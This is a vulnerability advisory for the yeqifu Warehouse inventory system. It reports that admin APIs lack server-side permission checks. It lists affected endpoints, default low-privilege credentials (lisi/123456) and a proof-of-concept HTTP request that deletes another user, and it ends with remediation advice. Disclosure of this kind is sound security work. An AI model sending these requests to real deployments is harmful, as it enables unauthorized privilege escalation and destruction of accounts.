# Warehouse — Missing API Authorization (WH-VULN-001)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT / master branch (2020) |
| **Type** | Missing Authorization / Broken Access Control |
| **CWE** | CWE-862 |
| **Authentication** | Low — any authenticated user (e.g. default `lisi/123456`) |

## Summary

The system implements RBAC with Shiro (`UserRealm` loads `percode` permissions), and Thymeleaf pages use `shiro:hasPermission` to hide UI buttons. However, **zero** `@RestController` methods use `@RequiresPermissions`. Any logged-in user can invoke administrative APIs (delete users, assign roles, clear cache, manage permissions) by sending HTTP requests directly.

## Root cause

**File:** All controllers under `com.yeqifu.sys.controller` and `com.yeqifu.bus.controller`

- `UserRealm.doGetAuthorizationInfo()` populates permissions into Shiro session.
- No controller method applies `@RequiresPermissions("user:delete")` or similar.
- Frontend-only checks in templates such as `userManager.html` (`shiro:hasPermission="user:delete"`).

## Affected endpoints (examples)

```
POST /user/deleteUser/{id}
POST /user/saveUserRole?uid=&ids=
POST /role/saveRolePermission?rid=&ids=
GET  /cache/removeAllCache
POST /permission/deletePermission
```

## Proof of Concept

**Step 1:** Login as low-privilege user `lisi` / `123456` (see `warehouse.sql`).

**Step 2:** Delete another user without `user:delete` permission:

```http
POST /user/deleteUser/14 HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Accept: application/json, text/plain, */*
Connection: close


```

**Expected:** `{"code":200,"msg":"删除成功"}`

## Impact

Complete vertical privilege escalation at API layer. Any compromised or default low-privilege account can perform full system administration, bypassing intended RBAC.

## Remediation

Add `@RequiresPermissions` on every sensitive endpoint matching `sys_permission.percode`. Enable Shiro method-level authorization (`AuthorizationAttributeSourceAdvisor` is already configured).

## References

- Audit: `SECURITY_AUDIT_REPORT.md` §VULN-001
- Yakit PoC: `POC_VERIFICATION_REPORT.md` §1
